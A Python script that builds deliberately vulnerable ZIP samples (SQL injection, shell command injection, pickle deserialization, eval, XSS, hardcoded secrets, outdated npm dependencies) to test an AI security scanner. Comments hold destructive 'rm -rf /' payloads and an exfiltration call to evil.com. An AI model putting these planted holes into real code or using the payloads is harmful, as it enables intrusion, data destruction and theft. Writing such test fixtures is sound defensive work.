# create_small_vulnerable_zips.py - Small focused vulnerability ZIPs
import zipfile
import io
import os

def create_zip_with_content(filename, content_dict):
    """Helper function to create ZIP with content"""
    zip_buffer = io.BytesIO()
    with zipfile.ZipFile(zip_buffer, 'w') as zf:
        for filename, content in content_dict.items():
            zf.writestr(filename, content)
    return zip_buffer

# ==================== PYTHON VULNERABILITIES ====================

def create_sql_injection_zip():
    """SQL Injection vulnerability"""
    return create_zip_with_content("sql_injection.zip", {
        "app.py": '''
import sqlite3

def get_user(username):
    conn = sqlite3.connect('users.db')
    cursor = conn.cursor()
    # VULNERABILITY: SQL Injection
    query = f"SELECT * FROM users WHERE username='{username}'"
    cursor.execute(query)
    return cursor.fetchone()

# Example usage that would be exploited:
# get_user("admin' OR '1'='1'--")
''',
        "readme.txt": "SQL Injection vulnerability - Use parameterized queries instead"
    })

def create_command_injection_zip():
    """Command Injection vulnerability"""
    return create_zip_with_content("command_injection.zip", {
        "utils.py": '''
import subprocess

def run_command(cmd):
    # VULNERABILITY: Command Injection
    result = subprocess.call(cmd, shell=True)
    return result

# Example exploitation:
# run_command("ls; rm -rf /")
''',
        "readme.txt": "Command Injection - Use shell=False and input validation"
    })

def create_hardcoded_secrets_zip():
    """Hardcoded secrets vulnerability"""
    return create_zip_with_content("hardcoded_secrets.zip", {
        "config.py": '''
# VULNERABILITY: Hardcoded secrets
API_KEY = "sk-1234567890abcdef"
DATABASE_PASSWORD = "super_secret_password_123"
JWT_SECRET = "my-jwt-secret-key"
AWS_ACCESS_KEY = "AKIAIOSFODNN7EXAMPLE"
AWS_SECRET_KEY = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
EMAIL_PASSWORD = "my-email-password-123"
''',
        "readme.txt": "Hardcoded secrets - Use environment variables"
    })

def create_xss_vulnerability_zip():
    """XSS vulnerability"""
    return create_zip_with_content("xss_vulnerability.zip", {
        "app.py": '''
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route('/user/<name>')
def user_profile(name):
    # VULNERABILITY: XSS via template injection
    template = f"<h1>Welcome {name}!</h1><script>alert('XSS')</script>"
    return render_template_string(template)

# Exploitation: visit /user/<script>alert('XSS')</script>
''',
        "readme.txt": "XSS vulnerability - Use proper template escaping"
    })

def create_insecure_deserialization_zip():
    """Insecure deserialization vulnerability"""
    return create_zip_with_content("insecure_deserialization.zip", {
        "serializer.py": '''
import pickle

def load_user_data(data):
    # VULNERABILITY: Insecure deserialization
    return pickle.loads(data)

# Dangerous: can execute arbitrary Python code!
# pickle.loads(b'cos\\nsystem\\n(S"rm -rf /"\\ntR.')
''',
        "readme.txt": "Insecure deserialization - Use safe serialization formats"
    })

# ==================== JAVASCRIPT VULNERABILITIES ====================

def create_xss_innerhtml_zip():
    """XSS via innerHTML vulnerability"""
    return create_zip_with_content("xss_innerhtml.zip", {
        "index.html": '''
<!DOCTYPE html>
<html>
<body>
    <input type="text" id="userInput" placeholder="Enter your name">
    <button onclick="displayInput()">Display</button>
    <div id="output"></div>
    
    <script>
        function displayInput() {
            const userInput = document.getElementById('userInput').value;
            // VULNERABILITY: XSS via innerHTML
            document.getElementById('output').innerHTML = userInput;
        }
    </script>
</body>
</html>
''',
        "readme.txt": "XSS via innerHTML - Use textContent or sanitize input"
    })

def create_code_injection_zip():
    """Code injection via eval() vulnerability"""
    return create_zip_with_content("code_injection.zip", {
        "app.js": '''
function processInput() {
    const userInput = document.getElementById('codeInput').value;
    // VULNERABILITY: Code injection via eval()
    const result = eval(userInput);
    console.log(result);
}

// Dangerous: user can input any JavaScript code!
// Example: alert('Hacked!') or fetch('http://evil.com/steal-data')
''',
        "readme.txt": "Code injection - Never use eval() with user input"
    })

def create_insecure_storage_zip():
    """Insecure localStorage vulnerability"""
    return create_zip_with_content("insecure_storage.zip", {
        "storage.js": '''
function saveCredentials() {
    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;
    const creditCard = document.getElementById('creditCard').value;
    
    // VULNERABILITY: Storing sensitive data in localStorage
    localStorage.setItem('username', username);
    localStorage.setItem('password', password); // Never store passwords!
    localStorage.setItem('creditCard', creditCard); // Never store credit cards!
    localStorage.setItem('apiKey', 'sk_test_1234567890abcdef');
}

function loadCredentials() {
    return {
        username: localStorage.getItem('username'),
        password: localStorage.getItem('password'),
        creditCard: localStorage.getItem('creditCard'),
        apiKey: localStorage.getItem('apiKey')
    };
}
''',
        "readme.txt": "Insecure storage - Never store sensitive data in localStorage"
    })

def create_http_insecure_zip():
    """Insecure HTTP requests vulnerability"""
    return create_zip_with_content("http_insecure.zip", {
        "api.js": '''
function makeAPIRequest() {
    // VULNERABILITY: Using HTTP instead of HTTPS
    fetch('http://api.example.com/sensitive-data', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Authorization': 'Bearer sk_test_1234567890abcdef'  // Hardcoded API key!
        },
        body: JSON.stringify({
            credit_card: '1234-5678-9012-3456',
            cvv: '123',
            ssn: '123-45-6789'
        })
    })
    .then(response => response.json())
    .then(data => console.log(data));
}

// All data sent over insecure HTTP connection!
''',
        "readme.txt": "Insecure HTTP - Always use HTTPS for sensitive data"
    })

def create_npm_vulnerable_zip():
    """Vulnerable npm dependencies"""
    return create_zip_with_content("npm_vulnerable.zip", {
        "package.json": '''
{
  "name": "vulnerable-app",
  "version": "1.0.0",
  "dependencies": {
    "lodash": "4.17.4",           # Known prototype pollution vulnerability
    "express": "4.16.0",          # Old version with security issues
    "jquery": "1.12.4",           # Very old jQuery with XSS issues
    "validator": "9.4.1",         # Old validator with bugs
    "helmet": "2.3.0",            # Old security middleware
    "cors": "2.8.4"               # Old CORS middleware
  }
}
''',
        "readme.txt": "Vulnerable dependencies - Update to latest secure versions"
    })

# ==================== MIXED VULNERABILITIES ====================

def create_mixed_vulnerabilities_zip():
    """Mixed Python backend + JavaScript frontend vulnerabilities"""
    return create_zip_with_content("mixed_vulnerabilities.zip", {
        "backend/app.py": '''
from flask import Flask, request, jsonify
import sqlite3

app = Flask(__name__)

# Python backend vulnerabilities
@app.route('/api/data', methods=['POST'])
def process_data():
    data = request.json.get('data')
    # SQL injection
    conn = sqlite3.connect('app.db')
    cursor = conn.cursor()
    cursor.execute(f"SELECT * FROM data WHERE value = '{data}'")
    return jsonify(cursor.fetchall())

@app.route('/api/execute', methods=['POST'])
def execute():
    code = request.json.get('code')
    # Code injection
    import subprocess
    result = subprocess.check_output(code, shell=True)
    return jsonify({"output": result.decode()})
''',
        "frontend/js/main.js": '''
// JavaScript frontend vulnerabilities

function login() {
    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;
    
    // XSS vulnerability
    document.getElementById('message').innerHTML = `Welcome ${username}!`;
    
    // Insecure storage
    localStorage.setItem('username', username);
    localStorage.setItem('password', password);
    
    // Insecure HTTP request
    fetch('http://api.example.com/login', {
        method: 'POST',
        body: JSON.stringify({username, password})
    });
}

function processInput() {
    const input = document.getElementById('userInput').value;
    const result = eval(input); // Code injection!
    document.getElementById('output').innerHTML = result;
}
''',
        "config.json": '''
{
    "api_keys": {
        "stripe": "sk_test_1234567890abcdef",
        "sendgrid": "SG.1234567890abcdef"
    },
    "database": {
        "password": "admin123"
    },
    "api_endpoint": "http://api.example.com"
}
''',
        "readme.txt": "Mixed vulnerabilities - Both backend and frontend issues"
    })

# ==================== CREATE ALL ZIP FILES ====================

def create_all_small_vulnerable_zips():
    """Create all small focused vulnerable ZIP files"""
    
    print("🛡️ Creating small focused vulnerable ZIP files...")
    print("=" * 60)
    
    os.makedirs("small_vulnerable_zips", exist_ok=True)
    
    # Python vulnerabilities
    vulnerabilities = [
        (create_sql_injection_zip, "sql_injection.zip", "SQL Injection vulnerability"),
        (create_command_injection_zip, "command_injection.zip", "Command Injection vulnerability"),
        (create_hardcoded_secrets_zip, "hardcoded_secrets.zip", "Hardcoded secrets vulnerability"),
        (create_xss_vulnerability_zip, "xss_vulnerability.zip", "XSS vulnerability"),
        (create_insecure_deserialization_zip, "insecure_deserialization.zip", "Insecure deserialization vulnerability"),
        
        # JavaScript vulnerabilities
        (create_xss_innerhtml_zip, "xss_innerhtml.zip", "XSS via innerHTML vulnerability"),
        (create_code_injection_zip, "code_injection.zip", "Code injection via eval() vulnerability"),
        (create_insecure_storage_zip, "insecure_storage.zip", "Insecure localStorage vulnerability"),
        (create_http_insecure_zip, "http_insecure.zip", "Insecure HTTP requests vulnerability"),
        (create_npm_vulnerable_zip, "npm_vulnerable.zip", "Vulnerable npm dependencies vulnerability"),
        
        # Mixed vulnerabilities
        (create_mixed_vulnerabilities_zip, "mixed_vulnerabilities.zip", "Mixed backend/frontend vulnerabilities")
    ]
    
    created_files = []
    
    for create_func, filename, description in vulnerabilities:
        print(f"🔍 Creating: {filename}")
        print(f"   📋 Description: {description}")
        
        zip_buffer = create_func()
        
        filepath = f"small_vulnerable_zips/{filename}"
        with open(filepath, "wb") as f:
            f.write(zip_buffer.getvalue())
        
        created_files.append({
            "filename": filename,
            "description": description,
            "path": filepath
        })
        
        print(f"   ✅ Created: {filename}")
        print()
    
    print("🎉 All small vulnerable ZIP files created!")
    print("\nCreated files:")
    for file_info in created_files:
        print(f"   📦 {file_info['filename']} - {file_info['description']}")
    
    print(f"\n📁 Location: small_vulnerable_zips/")
    print("\n💡 Ready to test with your AI Security Auditor!")
    print("   Each ZIP focuses on a specific vulnerability type.")
    print("   Perfect for testing specific security scanning capabilities.")

def test_small_vulnerable_zips():
    """Test all small vulnerable ZIP files"""
    
    print("\n🧪 TESTING SMALL VULNERABLE ZIP FILES")
    print("=" * 60)
    
    vulnerable_files = [
        ("small_vulnerable_zips/sql_injection.zip", "python", "SQL Injection"),
        ("small_vulnerable_zips/command_injection.zip", "python", "Command Injection"),
        ("small_vulnerable_zips/hardcoded_secrets.zip", "python", "Hardcoded Secrets"),
        ("small_vulnerable_zips/xss_vulnerability.zip", "python", "XSS Vulnerability"),
        ("small_vulnerable_zips/insecure_deserialization.zip", "python", "Insecure Deserialization"),
        ("small_vulnerable_zips/xss_innerhtml.zip", "javascript", "XSS via innerHTML"),
        ("small_vulnerable_zips/code_injection.zip", "javascript", "Code Injection"),
        ("small_vulnerable_zips/insecure_storage.zip", "javascript", "Insecure Storage"),
        ("small_vulnerable_zips/http_insecure.zip", "javascript", "Insecure HTTP"),
        ("small_vulnerable_zips/npm_vulnerable.zip", "javascript", "Vulnerable npm Dependencies"),
        ("small_vulnerable_zips/mixed_vulnerabilities.zip", "mixed", "Mixed Vulnerabilities")
    ]
    
    for filepath, project_type, vuln_type in vulnerable_files:
        if os.path.exists(filepath):
            print(f"\n🧪 Testing: {vuln_type}")
            print(f"📁 File: {os.path.basename(filepath)}")
            print(f"🔍 Type: {project_type}")
            
            try:
                with open(filepath, 'rb') as f:
                    files = {"file": (os.path.basename(filepath), f, "application/zip")}
                    
                    endpoint = "/scan-js" if project_type == "javascript" else "/scan"
                    
                    response = requests.post(
                        f"http://127.0.0.1:8000{endpoint}",
                        files=files,
                        timeout=60
                    )
                    
                    if response.status_code == 200:
                        result = response.json()
                        print(f"✅ Found: {result.get('vulnerabilities_count', 0)} vulnerabilities")
                        print(f"📊 AI Analysis: {result.get('ai_analysis', 'No analysis')[:100]}...")
                    else:
                        print(f"❌ Scan failed: {response.json().get('detail', 'Unknown error')}")
                        
            except Exception as e:
                print(f"❌ Test failed: {str(e)}")
        else:
            print(f"⚠️  File not found: {filepath}")

if __name__ == "__main__":
    print("🛡️ SMALL FOCUSED VULNERABLE ZIP FILES CREATOR")
    print("=" * 60)
    
    # Create all small vulnerable ZIPs
    create_all_small_vulnerable_zips()
    
    # Test them (optional)
    print("\n" + "="*60)
    print("🧪 Ready to test the vulnerable ZIPs!")
    print("💡 Run: python test_small_vulnerable_zips.py")
    print("   to test all created vulnerable ZIP files")